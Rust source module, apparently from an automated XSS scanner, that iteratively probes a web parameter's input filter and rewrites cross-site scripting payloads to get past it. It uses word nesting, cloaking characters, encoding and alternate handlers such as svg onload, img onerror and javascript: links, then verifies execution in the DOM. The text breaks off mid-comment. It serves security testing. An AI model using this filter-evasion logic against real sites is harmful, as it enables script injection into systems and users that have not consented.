//! Writes a payload so that what the filter makes of it is a payload.
//!
//! A filter that takes a word out once, or changes the first quote only, breaks every
//! payload of the catalog, and each in the same way. So one payload for the place of the
//! value is sent between two markers, and what stands between them in the page is compared
//! with it. A word that is gone is written into itself (`o` + `onload=` + `nload=`), a sign
//! that is changed once gets another one in front, one that is always gone is done without.
//! That is asked again, until the page has the payload, or nothing new is to be learned.

use super::check_dom_verification::{DomVerifyEvidenceOutcome, verify_dom_response};
use super::check_reflection::Echo;
use super::js_context_verify::svg_is_open;
use super::markers::{class_marker, close_marker, fill_markers, id_marker, open_marker};
use super::xss_common::apply_custom_alert_substitution;
use super::*;
use crate::parameter_analysis::copies::is_in_attribute;
use crate::parameter_analysis::{DelimiterType, InjectionContext};
use futures::StreamExt;
use std::ops::Range;
use std::sync::LazyLock;
use std::sync::atomic::AtomicBool;

/// Payloads before the first question. By then most parameters that can be exploited are.
pub(super) const PAYLOADS_BEFORE: usize = 7;

/// Questions for one payload.
const ROUNDS: usize = 11;

/// What leads from the place of the value to where code runs.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(super) enum Way {
    /// An element of its own.
    Element,
    /// A handler for the tag that the value is in, behind this quote.
    Handler(char),
    /// Code, between these two.
    Code(&'static str, &'static str),
    Address,
}

/// When the handler of a tag fires that the value is in.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
enum Event {
    /// Whenever the tag is there. The name has another `on` in it.
    #[default]
    Shown,
    /// With a key, also on what is not to be seen.
    Key,
    /// With another button of the mouse. Few lists of handlers have it.
    Rare,
    /// On what the tag loads.
    Loaded,
}

/// What a payload has to do without.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
struct Without {
    space: bool,
    parens: bool,
    /// The name of the dialog in one piece.
    name: bool,
    /// The `>` at the end.
    end: bool,
    /// Letters that come back as they are.
    case: bool,
    /// Handlers: a `<script>` instead.
    handler: bool,
    /// `<svg>`: an `<img>` instead.
    svg: bool,
}

/// What the server makes of a value after it has filtered it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(super) enum Decodes {
    Nothing,
    /// Percent escapes, once more than its web server. With what a `%` is sent as.
    Url(&'static str),
    Entities,
}

impl Decodes {
    /// `text` so that the server makes it of this.
    pub(super) fn spell(self, text: &str) -> String {
        match self {
            Self::Nothing => text.to_string(),
            Self::Url(percent) => {
                let bytes = text.bytes();
                bytes.map(|byte| format!("{percent}{byte:02X}")).collect()
            }
            Self::Entities => in_references(text),
        }
    }
}

/// What to try next on a filter that wants nothing of a payload.
#[derive(Clone, Copy)]
enum Step {
    Decode,
    Cloak,
    Space,
    Script,
    Link,
    Name,
    Rest,
    Short,
}

const STEPS: [Step; 8] = [
    Step::Decode,
    Step::Cloak,
    Step::Space,
    Step::Script,
    Step::Link,
    Step::Name,
    Step::Rest,
    Step::Short,
];

/// A payload on its way through a filter.
struct Draft {
    way: Way,
    closer: String,
    without: Without,
    event: Event,
    /// Words that the filter takes out, in the order they are written into themselves.
    words: Vec<String>,
    /// Signs for the filter to change instead of those of the payload.
    bait: String,
    /// A sign that the filter takes out, to hide words from what looks for them before.
    cloak: Option<char>,
    /// The parameter takes so few characters.
    limit: Option<usize>,
    /// As few characters as can be, without markers around them.
    bare: bool,
    /// The shortest call there is.
    print: bool,
    /// An element with an address instead of a handler.
    link: bool,
    /// The filter looks at the first or the last sign of a value, so one that is sent has a
    /// letter in front and behind. `None` as long as that is not known.
    padded: Option<bool>,
    /// It has a `"` around each value, and so needs no white space.
    quotes: bool,
    /// The filter lets no tag with a `>` behind it through. What needs one is of no use.
    unclosed: bool,
    /// How it is spelled for the server to decode.
    spelled: Option<Decodes>,
    /// How many of [`STEPS`] are done.
    steps: usize,
    /// The call that shows a dialog, and the same without parentheses.
    dialog: [String; 2],
}

/// How the questions for a draft ended.
enum End {
    /// With this payload, which is proven to run as the filter leaves it.
    Runs {
        sent: Payload,
        left: String,
        verdict: Box<DomVerifyEvidenceOutcome>,
    },
    /// The filter answered all of them, and none of the answers helps.
    NoWay,
    /// Another payload may do better.
    Unknown,
    /// The filter lets a harmless value through, and nothing of this one.
    Refused(Box<Draft>),
}

/// What the questions for all drafts of a parameter have in common.
pub(super) struct Asking<'a> {
    pub(super) param: &'a Param,
    pub(super) waf_streak: &'a AtomicU32,
    /// `None` in it if a harmless value does not come back.
    decodes: tokio::sync::OnceCell<Option<Decodes>>,
    /// One of the drafts runs.
    is_done: AtomicBool,
    /// The page does not make the same of the value everywhere.
    copies_differ: AtomicBool,
    /// The status of a harmless value.
    harmless_status: tokio::sync::OnceCell<u16>,
    /// What [`waf_search`] did not find has been looked for.
    is_searched: bool,
}

impl<'a> Asking<'a> {
    fn new(param: &'a Param, state: &ParamScanState, waf_streak: &'a AtomicU32) -> Self {
        use tokio::sync::OnceCell;
        Self {
            param,
            waf_streak,
            decodes: OnceCell::new_with(state.decodes),
            is_done: AtomicBool::new(false),
            copies_differ: AtomicBool::new(false),
            harmless_status: OnceCell::new_with(state.harmless_status),
            is_searched: false,
        }
    }
}

/// What a question stands between: `""` if there are only `room` characters for it. A page
/// that shows earlier questions as well needs marks that no other one has (`is_unique`), or
/// what the filter made of those is taken for the answer.
fn marks(room: Option<usize>, is_unique: bool) -> (String, String) {
    let id = |len: usize| {
        let id = crate::utils::make_scan_id("question");
        (id[..len].to_string(), id[len..2 * len].to_string())
    };
    match room {
        None if is_unique => {
            let (open, close) = id(8);
            (format!("dlx{open}"), format!("xld{close}"))
        }
        None => (open_marker().to_string(), close_marker().to_string()),
        // The usual ones would not leave room for much.
        Some(6..) if is_unique => {
            let (open, close) = id(2);
            (format!("z{open}"), format!("{close}z"))
        }
        Some(6..) => ("zq7".to_string(), "7qz".to_string()),
        Some(_) => Default::default(),
    }
}

impl Draft {
    fn new(way: Way, closer: String) -> Self {
        Self {
            way,
            closer,
            without: Without::default(),
            event: Event::default(),
            words: Vec::new(),
            bait: String::new(),
            cloak: None,
            limit: None,
            bare: false,
            print: false,
            link: false,
            padded: None,
            quotes: true,
            unclosed: false,
            spelled: None,
            steps: 0,
            dialog: ["alert(1)", "alert`1`"].map(String::from),
        }
    }

    /// What is to stand in the page.
    fn wanted(&self) -> String {
        let Without {
            space,
            parens,
            name,
            end,
            case,
            handler,
            svg,
        } = self.without;
        // One that opens its own tag is known by its code as well.
        let is_short = self.limit.is_some() || self.bare;
        let in_markup = !matches!(self.way, Way::Code(..));
        let [plain, without_parens] = &self.dialog;
        let call = match (case && in_markup, name, parens) {
            (true, ..) => crate::payload::synthesis::REFERENCE_CALL,
            (_, false, false) => plain,
            (_, false, true) => without_parens,
            (_, true, _) if self.print => "print()",
            (_, true, false) => "self[`al`+`ert`](1)",
            (_, true, true) => "self[`al`+`ert`]`1`",
        };
        let payload = match self.way {
            Way::Element if self.link => {
                let address = in_references(&format!("javascript:{plain}"));
                let tag = match self.quotes {
                    true => format!("<a/href=\"{address}\"/class=\"{{CLASS}}\">"),
                    false => format!("<a href={address} class={{CLASS}}>"),
                };
                // There has to be something to click, which makes no word with what follows.
                format!("{}{tag}x.", self.closer)
            }
            Way::Element if handler => format!("{}<script>{{JS}}</script>", self.closer),
            // The usual handlers may be refused as well.
            Way::Element if self.event == Event::Rare => {
                format!("{}<details/open/ontoggle={{JS}}//", self.closer)
            }
            Way::Element => {
                let element = match (svg, space) {
                    (true, true) => "<img/src/onerror={JS}",
                    (true, false) => "<img src=x onerror={JS}",
                    (false, true) => "<svg/onload={JS}",
                    (false, false) => "<svg onload={JS}",
                };
                let tag = match (space, end) {
                    (true, true) => format!("{element}//"),
                    (true, false) => format!("{element}>"),
                    (false, true) if is_short => format!("{element} "),
                    (false, false) if is_short => format!("{element}>"),
                    (false, true) => format!("{element} class={{CLASS}} "),
                    (false, false) => format!("{element} class={{CLASS}}>"),
                };
                format!("{}{tag}", self.closer)
            }
            Way::Handler(quote) => {
                let other = if quote == '"' { '\'' } else { '"' };
                let name = match self.event {
                    Event::Loaded => "onerror",
                    Event::Rare => "onauxclick",
                    Event::Shown | Event::Key => "onclick",
                };
                let attributes = match (space, quote, self.event) {
                    // For the place of a name in a tag.
                    (true, ' ', _) => "{N}={JS}",
                    // The filter may count the quotes. That of the page is in the comment.
                    (true, ..) if self.limit.is_none() && self.bare => "{Q}/{N}={JS}//",
                    // The quote behind the value ends it.
                    (true, ..) if is_short => "{Q}/{N}={Q}{JS}",
                    (true, _, Event::Loaded) => {
                        "{Q}/onerror={O}{JS}{O}/onload={O}{JS}{O}/id={O}{ID}{O}/x={Q}"
                    }
                    (true, _, Event::Shown) => {
                        "{Q}/style={O}content-visibility:auto{O}/oncontentvisibilityautostatechange={O}{JS}{O}/id={O}{ID}{O}/x={Q}"
                    }
                    (true, _, Event::Key) => "{Q}/onmouseover={O}{JS}{O}/id={O}{ID}{O}/x={Q}",
                    (true, _, Event::Rare) => "{Q}/{N}={O}{JS}{O}/id={O}{ID}{O}/x={Q}",
                    (_, ' ', _) if is_short => "x {N}={JS} ",
                    _ if is_short => "{Q} {N}={Q}{JS}",
                    (_, ' ', Event::Shown) => {
                        "x style=content-visibility:auto oncontentvisibilityautostatechange={JS} class={CLASS} "
                    }
                    (_, ' ', Event::Key) => "x accesskey=x onclick={JS} class={CLASS} ",
                    (_, ' ', Event::Rare) => "x {N}={JS} class={CLASS} ",
                    (_, ' ', Event::Loaded) => "x onerror={JS} onload={JS} class={CLASS} ",
                    (.., Event::Shown) => {
                        "{Q} style=content-visibility:auto oncontentvisibilityautostatechange={JS} class={CLASS} x={Q}"
                    }
                    (.., Event::Key) => "{Q} accesskey=x onclick={JS} class={CLASS} x={Q}",
                    (.., Event::Rare) => "{Q} {N}={JS} class={CLASS} x={Q}",
                    (.., Event::Loaded) => "{Q} onerror={JS} onload={JS} class={CLASS} x={Q}",
                };
                attributes
                    .replace("{N}", name)
                    .replace("{Q}", &quote.to_string())
                    .replace("{O}", &other.to_string())
            }
            Way::Code(before, after) => format!("{before}{{JS}}{after}"),
            Way::Address => "javascript:{JS}".to_string(),
        };
        fill_markers(&payload.replace("{JS}", call))
    }

    /// What is to stand in the page, and what to send for it, if that is not too long.
    fn write(&mut self) -> Option<(String, String)> {
        let left = self.wanted();
        let sent = self.sent(&left);
        match self.limit {
            Some(chars) if sent.len() > chars => {
                if std::mem::replace(&mut self.print, true) {
                    return None;
                }
                self.without.name = true;
                self.write()
            }
            _ => Some((left, sent)),
        }
    }

    /// `wanted` as it is in one of `copies`, some of which may be `in_attribute`.
    fn arrived(&self, wanted: &str, copies: &[&str], in_attribute: bool) -> Option<String> {
        if copies.iter().any(|copy| copy.contains(wanted)) {
            return Some(wanted.to_string());
        }
        // Where the code is in references, no one minds the case of the rest.
        let any_case = self.without.case || self.link;
        let has = |copy: &str| match any_case {
            true => (copy.to_ascii_lowercase()).contains(&wanted.to_ascii_lowercase()),
            false => copy.contains(wanted),
        };
        let is_same = |copy: &&&str| match self.way {
            // The script of a handler is read with its references decoded.
            Way::Code(..) => in_attribute && decode_html_entities(copy).contains(wanted),
            // The browser drops these from an address.
            Way::Address => has(&copy.replace(['\t', '\n', '\r'], "")),
            // A `\` ends no value of an attribute, and escapes nothing there.
            _ => has(&copy.replace('\\', "")),
        };
        copies.iter().find(is_same).map(|copy| copy.to_string())
    }

    /// What arrived if the filter took out no more than the end tag that `wanted` starts with.
    /// One copy of the value may need none.
    fn arrived_without_end_tag(&self, wanted: &str, copies: &[&str]) -> Option<String> {
        let behind = wanted.strip_prefix("</")?.split_once('>')?.1;
        let is_same = |copy: &&&str| copy.trim_start_matches('<') == &behind[1..];
        let is_tag = matches!(self.way, Way::Element) && behind.starts_with('<');
        let found = copies.iter().filter(|_| is_tag).find(is_same);
        found.map(|copy| copy.to_string())
    }

    /// What to send for `wanted`.
    fn sent(&self, wanted: &str) -> String {
        let mut sent = wanted.to_string();
        for word in &self.words {
            sent = sent.replace(word.as_str(), &nested(word));
        }
        if let Some(sign) = self.cloak {
            sent = cloaked(&sent, sign);
        }
        let sent = format!("{}{sent}", self.bait);
        self.spelled.map_or(sent.clone(), |by| by.spell(&sent))
    }

    /// Fold in what the filter made of `wanted`. `false` if there is nothing new in it, or
    /// nothing to do about it.
    fn learn(&mut self, wanted: &str, shown: &str) -> bool {
        let wanted = format!("{}{wanted}", self.bait);
        let before = self.question();
        for (at, now) in changes(&wanted, shown) {
            if at.start < self.bait.len() {
                continue;
            }
            let was = &wanted[at];
            let letters = was.chars().filter(char::is_ascii_alphanumeric).count();
            if now.eq_ignore_ascii_case(was) {
                self.without.case = true;
            } else if now.is_empty() && was.starts_with('<') && was.ends_with('>') {
                // Nothing for a link, and what comes after it has not been tried.
                if !self.link {
                    (self.without.end, self.without.svg) = (true, true);
                }
            } else if now.is_empty() && letters > 1 {
                for word in words_in(was) {
                    self.take_out(word);
                }
            } else if letters == 0 {
                for sign in was.chars() {
                    // One in a handler is read as what it stands for.
                    if matches!(sign, '(' | ')' | '`') && now.starts_with('&') {
                        continue;
                    }
                    self.do_without(sign, shown);
                }
            }
        }
        before != self.question()
    }

    /// What is asked next. The same once more would tell nothing new.
    fn question(&self) -> (String, bool) {
        (self.sent(&self.wanted()), self.bare)
    }

    /// The filter takes `word` out.
    fn take_out(&mut self, word: &str) {
        // As often as filters look again.
        const TIMES: usize = 2;
        let times = self.words.iter().filter(|w| *w == word).count();
        if has_two_starts(word) && times > 0 {
            self.event = Event::Key;
        } else if times < TIMES {
            self.words.push(word.to_string());
        } else if self.way == Way::Address && self.cloak.is_none() {
            // One that looks until nothing is left finds no word in two pieces.
            self.words.clear();
            self.cloak = Some('\t');
        } else if ["alert", "ALERT"].iter().any(|name| word.contains(name)) {
            self.without.name = true;
        }
    }

    /// It arrived and does not run where it is. Another event may fire on the same tag, and
    /// another element run in the same place. `false` if there is none left.
    fn change(&mut self) -> bool {
        let is_short = self.limit.is_some() || self.bare;
        match (self.way, self.event) {
            (Way::Handler(_), Event::Shown) if !is_short && !self.without.space => {
                self.event = Event::Key;
            }
            (Way::Handler(_), Event::Shown | Event::Key | Event::Rare) => {
                self.event = Event::Loaded;
            }
            (Way::Element, _) if !self.without.svg && !self.without.handler => {
                self.without.svg = true;
            }
            _ => return false,
        }
        true
    }

    /// Whether the filter leaves in what was to hide the words from it, or changed a sign
    /// that it lets through elsewhere, so that something in the payload made it.
    fn is_refused(&mut self, wanted: &str, shown: &str, param: &Param) -> bool {
        let Some(filter) = &param.filter else {
            return false;
        };
        let stays = |sign: &char| shown.matches(*sign).count() > wanted.matches(*sign).count();
        if let Some(sign) = self.cloak.take_if(|sign| stays(sign)) {
            // It takes out the first one only.
            if !sign.is_ascii_whitespace() {
                self.bait.push(sign);
            }
            return true;
        }
        self.bait.is_empty()
            && changes(wanted, shown).into_iter().any(|(at, now)| {
                let was = &wanted[at];
                was.len() == 1
                    && !now.is_empty()
                    // A page that escapes a value for a word leaves none as it is.
                    && !shown.contains(was)
                    && matches!(was, "<" | "\"" | "'")
                    && was.chars().all(|sign| filter.allowed.contains(&sign))
            })
    }

    /// The filter wants nothing of it, for one thing in it or another. `false` if there is
    /// nothing left to try.
    fn refuse(&mut self, removed: Option<char>, decodes: Decodes) -> bool {
        let before = self.question();
        let Some(step) = STEPS.get(self.steps) else {
            return false;
        };
        self.steps += 1;
        match step {
            Step::Decode if decodes != Decodes::Nothing => self.spelled = Some(decodes),
            Step::Decode => {}
            // A filter that takes a sign out may do so after it has looked. White space it
            // may take out as well, which the probe does not tell.
            Step::Cloak if self.bait.is_empty() => {
                // An address does without white space, so there it may stay as well.
                let space = if self.way == Way::Address { '\t' } else { ' ' };
                self.cloak = Some(removed.unwrap_or(space));
                self.without.space |= removed.is_none();
                self.without.end &= self.cloak != Some('<');
            }
            Step::Cloak => {}
            Step::Space => {
                self.cloak = match self.cloak {
                    // The filter may know one kind of it only.
                    Some('\t') => Some(' '),
                    cloak => cloak.filter(|sign| *sign != ' '),
                };
                self.without.space = true;
            }
            Step::Script => {
                self.without.handler = self.way == Way::Element && !self.unclosed;
                if matches!(self.way, Way::Handler(_)) || self.unclosed {
                    self.event = Event::Rare;
                }
            }
            // It is long, and names nothing but an element that many filters let through.
            Step::Link => {
                self.link = self.way == Way::Element && self.limit.is_none() && !self.unclosed;
            }
            Step::Name => {
                self.link = false;
                self.cloak = self.cloak.map(|sign| if sign == ' ' { '\t' } else { sign });
                self.without.handler = false;
                self.without.name = true;
                // Twice the same handler would tell nothing new. This one is longer.
                self.without.svg |=
                    self.way == Way::Element && !self.unclosed && self.limit.is_none();
            }
            Step::Rest => (self.without.parens, self.without.end) = (true, true),
            Step::Short => {
                (self.bare, self.print, self.without.name) = (true, true, true);
                self.without.svg = false;
                self.cloak = None;
            }
        }
        before != self.question() || self.refuse(removed, decodes)
    }

    /// Go on with a link, if none was tried. It needs no handler and other names.
    fn take_link(&mut self) -> bool {
        let link = STEPS.iter().position(|step| matches!(step, Step::Link));
        let Some(link) = link.filter(|link| self.steps <= *link) else {
            return false;
        };
        self.steps = link + 1;
        self.link = self.way == Way::Element && self.limit.is_none() && !self.unclosed;
        self.link
    }

    /// `sign` did not come through where the payload needs it.
    fn do_without(&mut self, sign: char, shown: &str) {
        match sign {
            // The filter changes the first one only, or there is but one to tell by.
            _ if !self.bait.contains(sign)
                && matches!(sign, '<' | '>' | '"' | '\'')
                && (shown.contains(sign) || sign == '<' || sign == '>' && self.link) =>
            {
                self.bait.push(sign);
            }
            ' ' => self.without.space = true,
            '(' | ')' => self.without.parens = true,
            '>' => self.without.end = true,
            '"' if self.link => self.quotes = false,
            '=' => self.without.handler = self.way == Way::Element,
            _ => {}
        }
    }
}

/// `text` with the markers in it as they were sent. A filter may have changed their case.
pub(super) fn with_own_markers(text: &str) -> String {
    let mut text = text.to_string();
    for marker in [class_marker(), id_marker()] {
        // This changes no length.
        let lower = text.to_ascii_lowercase();
        for (at, _) in lower.match_indices(marker) {
            text.replace_range(at..at + marker.len(), marker);
        }
    }
    text
}

/// `text` in character references.
pub(super) fn in_references(text: &str) -> String {
    let codes = text.chars().map(u32::from);
    codes.map(|code| format!("&#{code};")).collect()
}

/// Whether a filter for `on…=` finds a second handler within the name of this one.
fn has_two_starts(word: &str) -> bool {
    word.starts_with("on") && word[1..].contains("on")
}

/// `word`, which is left of this once it is taken out of it.
fn nested(word: &str) -> String {
    if has_two_starts(word) {
        return word.replace("on", "oonx=n");
    }
    let first = word.chars().next().map_or(0, char::len_utf8);
    format!("{}{word}{}", &word[..first], &word[first..])
}

/// The parts of a piece of a payload that a filter may know one by one.
fn words_in(piece: &str) -> impl Iterator<Item = &str> {
    static WORD: LazyLock<regex::Regex> = LazyLock::new(|| {
        regex::Regex::new(r"(?i)on[a-z]+\s*=|</?[a-z]+|alert|javascript:|[a-z]{2,}")
            .expect("static regex")
    });
    WORD.find_iter(piece).map(|word| word.as_str())
}

/// `payload` with `sign` in every word that a filter may look for, and behind every `<`.
fn cloaked(payload: &str, sign: char) -> String {
    let marker = class_marker();
    let mut out = String::with_capacity(payload.len() + 8);
    let mut word = 0;
    for (at, c) in payload.char_indices() {
        if c.is_ascii_alphanumeric() {
            word += 1;
        } else {
            word = 0;
        }
        let in_marker = payload[..at]
            .rfind(marker)
            .is_some_and(|m| at < m + marker.len())
            || payload[at..].starts_with(marker);
        // The scheme has another word in it.
        let is_in_scheme = word == 6 && payload[..at].ends_with("javas");
        if (word == 2 || is_in_scheme) && !in_marker {
            out.push(sign);
        }
        out.push(c);
        if c == '<' && sign != '<' {
            out.push(sign);
        }
    }
    out
}

/// Where `now` differs from `was`: the piece of `was`, and what stands there instead.
fn changes<'a>(was: &str, now: &'a str) -> Vec<(Range<usize>, &'a str)> {
    fn compare<'a>(
        (was, from): (&str, usize),
        now: &'a str,
        out: &mut Vec<(Range<usize>, &'a str)>,
    ) {
        let (in_was, in_now, len) = longest_common(was, now);
        if len == 0 {
            if !(was.is_empty() && now.is_empty()) {
                out.push((from..from + was.len(), now));
            }
            return;
        }
        compare((&was[..in_was], from), &now[..in_now], out);
        let end = in_was + len;
        compare((&was[end..], from + end), &now[in_now + len..], out);
    }
    let mut out = Vec::new();
    compare((was, 0), now, &mut out);
    out
}

/// The longest piece that both texts have: where it starts in each, and its length.
fn longest_common(a: &str, b: &str) -> (usize, usize, usize) {
    let mut best = (0, 0, 0);
    let (left, right) = (a.as_bytes(), b.as_bytes());
    let mut row = vec![0usize; right.len() + 1];
    for (i, in_left) in left.iter().enumerate() {
        let mut diagonal = 0;
        for (j, in_right) in right.iter().enumerate() {
            let len = if in_left == in_right { diagonal + 1 } else { 0 };
            diagonal = std::mem::replace(&mut row[j + 1], len);
            let (start_a, start_b) = (i + 1 - len, j + 1 - len);
            let is_whole = a.is_char_boundary(start_a)
                && a.is_char_boundary(i + 1)
                && b.is_char_boundary(start_b)
                && b.is_char_boundary(j + 1);
            if len > best.2 && is_whole {
                best = (start_a, start_b, len);
            }
        }
    }
    best
}

/// What stands between the two markers in the copies that `page` has.
fn shown_in<'a>(page: &'a str, (open, close): (&str, &str)) -> Vec<&'a str> {
    /// More than a filter makes of a question.
    const LONGEST: usize = 2000;
    /// More than a page has of a value. A hostile one may have any number.
    const MOST: usize = 32;
    let lower = page.to_ascii_lowercase();
    let mut starts = lower.match_indices(open).map(|(at, _)| at).peekable();
    let copies = std::iter::from_fn(|| {
        let start = starts.next()? + open.len();
        let far = lower.floor_char_boundary(start + LONGEST + close.len());
        // Another copy in between: this one lost its end.
        let end = starts.peek().map_or(far, |next| far.min(*next).max(start));
        let len = lower[start..end].find(close);
        Some(len.map(|len| &page[start..start + len]))
    });
    copies.flatten().take(MOST).collect()
}

/// The ways out of the place that the value of `param` is in.
fn ways(param: &Param) -> Vec<Way> {
    use DelimiterType::{Backtick, Comment, DoubleQuote, SingleQuote};
    let quote = |delimiter: &Option<DelimiterType>| match delimiter {
        Some(DoubleQuote) => '"',
        Some(SingleQuote) => '\'',
        _ => ' ',
    };
    match &param.injection_context {
        Some(InjectionContext::Attribute(d)) => vec![Way::Handler(quote(d)), Way::Element],
        Some(InjectionContext::AttributeUrl(d)) => {
            vec![Way::Address, Way::Handler(quote(d)), Way::Element]
        }
        Some(InjectionContext::Javascript(d)) => {
            let code = match d {
                Some(DoubleQuote) => Way::Code("\"-", "-\""),
                Some(SingleQuote) => Way::Code("'-", "-'"),
                Some(Backtick) => Way::Code("${", "}"),
                Some(Comment) => Way::Code("*/", "/*"),
                None => Way::Code("", ""),
            };
            vec![code, Way::Element]
        }
        None | Some(InjectionContext::Html(_) | InjectionContext::Css(_)) => vec![Way::Element],
    }
}

impl ScanWorkerCtx {
    /// Whether the filter of `param` can be asked what it makes of a payload.
    fn may_rewrite(&self, param: &Param, state: &ParamScanState) -> bool {
        (!state.rewritten || state.other_end.is_some())
            && !self.args.sxss
            && !self.args.only_custom_payload
            && !self.args.deep_scan
            // Asked once what it makes of the characters.
            && param.valid_specials.is_some()
            && !sample_is_enough(param, &self.args)
    }

    /// Look for a payload that the filter of `param` turns into one that runs. `true` if
    /// there is one: the DOM phase starts with it. Tried once, and again if another way out
    /// is found than the one that was tried.
    pub(super) async fn rewrite(
        &self,
        param: &Param,
        state: &mut ParamScanState,
        waf_streak: &AtomicU32,
    ) -> bool {
        if !self.may_rewrite(param, state) {
            return false;
        }
        let other_end = state.other_end.take();
        let ways = match &other_end {
            Some(_) => vec![Way::Element],
            None => ways(param),
        };
        let first_sign = if param.changes_first_lt { "<" } else { "" };
        let own = || (first_sign.to_string(), tag_probe::closer(param));
        let (bait, closer) = other_end.unwrap_or_else(own);
        let limit = state.length_watch.limit.or(param.length_limit);
        // Longer than all that is asked, but for a link.
        let limit = limit.map(|limit| limit.chars).filter(|&chars| chars < 160);
        let mut asking = Asking {
            is_searched: !self.may_search(),
            ..Asking::new(param, state, waf_streak)
        };
        let dialog = ["alert(1)", "alert`1`"].map(|call| {
            let calls = vec![call.to_string()];
            apply_custom_alert_substitution(calls, &self.args).concat()
        });
        let drafts = ways.iter().map(|&way| {
            let unclosed = state.refuses_closed_tags && way == Way::Element;
            let without = Without {
                space: unclosed,
                end: unclosed,
                ..Without::default()
            };
            Draft {
                without,
                unclosed,
                limit,
                dialog: dialog.clone(),
                bait: bait.clone(),
                ..Draft::new(way, closer.clone())
            }
        });
        let drafts: Vec<Draft> = drafts.collect();
        // Another copy may be in an element that this does not end.
        let is_first = !std::mem::replace(&mut state.rewritten, true);
        let raw_text = param
            .ways_out
            .iter()
            .flat_map(|ways| ways.raw_text_elements());
        let mut ends = raw_text.map(|name| format!("</{name}>"));
        let own_end = closer.to_ascii_lowercase();
        let one_more = ends.find(|end| is_first && !own_end.contains(end.as_str()));
        let (mut all_asked, mut is_searched) = (true, false);
        let mut ends = self.ask_for_all(&asking, drafts).await;
        let is_refused = ends.iter().any(|end| matches!(end, End::Refused(_)));
        let runs = |ends: &[End]| ends.iter().any(|end| matches!(end, End::Runs { .. }));
        if is_refused && !runs(&ends) {
            let search = self.search_around(&asking, &ways, &closer, limit, &state.refused);
            let is_settled = match Box::pin(search).await {
                Ok((sent, verdict)) => {
                    crate::dbg_log!("param {}: {sent:?} gets past the filter", param.name);
                    state.for_allowed_tags.push(sent.clone());
                    state.dom_reuse.insert(sent, verdict);
                    return true;
                }
                Err(is_settled) => is_settled,
            };
            is_searched = is_settled && self.may_skip_payloads() && !self.cancelled();
            asking.is_searched = true;
            let mut left = Vec::new();
            ends.retain_mut(|end| match end {
                End::Refused(draft) => {
                    left.push(std::mem::replace(
                        &mut **draft,
                        Draft::new(Way::Address, String::new()),
                    ));
                    false
                }
                _ => true,
            });
            ends.extend(self.ask_for_all(&asking, left).await);
        }
        for end in ends {
            match end {
                End::Runs {
                    sent,
                    left,
                    verdict,
                } => {
                    state.for_allowed_tags.push(sent.clone());
                    state.dom_reuse.insert(sent.clone(), *verdict);
                    state.left_by_filter = Some((sent, left));
                    return true;
                }
                End::NoWay => {}
                End::Unknown | End::Refused(_) => all_asked = false,
            }
        }
        crate::dbg_log!("param {}: no rewritten payload runs", param.name);
        if let Some(end) = one_more {
            state.other_end = Some((first_sign.to_string(), end));
            return Box::pin(self.rewrite(param, state, waf_streak)).await;
        }
        // One of several copies may have a filter and a place of its own.
        if all_asked && !asking.copies_differ.load(Ordering::Relaxed) {
            state.repeats.be_strict(is_searched, param.in_code_string);
        }
        false
    }

    /// How the questions for each of `drafts` end.
    async fn ask_for_all(&self, asking: &Asking<'_>, drafts: Vec<Draft>) -> Vec<End> {
        let drafts = drafts.into_iter().map(|draft| self.draft(asking, draft));
        let drafts = futures::stream::iter(drafts).buffered(self.request_concurrency());
        drafts.collect().await
    }

    /// Whether to look for spellings that a WAF does not know.
    fn may_search(&self) -> bool {
        self.args.waf_bypass != "off"
    }

    /// The verdict on `sent`, of which the filter leaves `left`, if it runs. `Err` with
    /// whether the page has it at all: a filter may see it only without the markers.
    pub(super) async fn prove(
        &self,
        asking: &Asking<'_>,
        sent: &str,
        left: &str,
    ) -> Result<DomVerifyEvidenceOutcome, bool> {
        let (_, body, status, xml, dom, inline_blocked, ..) = self
            .fetch_reflection(asking.param, sent, asking.waf_streak, true)
            .await;
        let arrived = body.as_ref().is_some_and(|body| body.text.contains(left));
        let Some(body) = body.filter(|body| body.renderable && !body.js_content_type) else {
            return Err(arrived);
        };
        let verdict = match dom {
            Some(dom) if sent == left && dom.outcome.verified => dom,
            _ if xml => return Err(arrived),
            // Its code is what the filter left of it: written twice, a handler has no name
            // that is known, and a marker without code proves less.
            _ => {
                let left = with_own_markers(left);
                verify_dom_response(status, "text/html", &mut Echo::new(&body.text, &left))
                    .with_inline_blocked(inline_blocked)
            }
        };
        match verdict.outcome.verified {
            true => Ok(verdict),
            false => Err(arrived),
        }
    }

    /// [`Self::prove`] for `draft`, of which the filter may take `sent` only between letters.
    /// With what was sent.
    async fn prove_draft(
        &self,
        asking: &Asking<'_>,
        draft: &mut Draft,
        sent: &str,
        left: &str,
    ) -> (String, Result<DomVerifyEvidenceOutcome, bool>) {
        let padded = format!("x{sent}x");
        let fits = draft.limit.is_none_or(|chars| padded.len() <= chars);
        // The letter would make one word with another.
        let starts_with_sign = !sent.starts_with(|c: char| c.is_ascii_alphanumeric());
        let may_pad = fits && !draft.bare && starts_with_sign;
        if !may_pad || draft.padded != Some(true) {
            let verdict = self.prove(asking, sent, left).await;
            if !may_pad || draft.padded.is_some() || !matches!(verdict, Err(false)) {
                return (sent.to_string(), verdict);
            }
        }
        let verdict = self.prove(asking, &padded, left).await;
        let arrived = !matches!(verdict, Err(false));
        draft.padded.get_or_insert(arrived);
        (padded, verdict)
    }

    /// Whether the page of a harmless value has something that `left` would be taken for, or
    /// there is no such page to tell.
    async fn has_its_own(&self, asking: &Asking<'_>, left: &str) -> bool {
        let value = "zq7".to_string();
        let page = self.page_for(asking.param, value, asking.waf_streak).await;
        page.is_empty()
            || verify_dom_response(200, "text/html", &mut Echo::new(&page, left))
                .outcome
                .verified
    }

    /// The page of `value`, empty if it is refused. An error page that shows the value says
    /// nothing of the filter that the page itself has.
    async fn page_that_takes(&self, asking: &Asking<'_>, value: &str) -> String {
        let (param, waf_streak) = (asking.param, asking.waf_streak);
        let answer = self.fetch_reflection(param, value, waf_streak, false).await;
        let (_, body, status, ..) = answer;
        let harmless_status = || async {
            let marker = crate::scanning::markers::bracketed_marker();
            let answer = self.fetch_reflection(param, marker, waf_streak, false);
            answer.await.2
        };
        let is_refused = status >= 400 && {
            let status_of = &asking.harmless_status;
            status != *status_of.get_or_init(harmless_status).await
        };
        let body = body.filter(|_| !is_refused);
        body.map_or_else(String::new, |body| body.text)
    }

    /// Whether the server decodes a value behind the filter, and lets out what it makes of
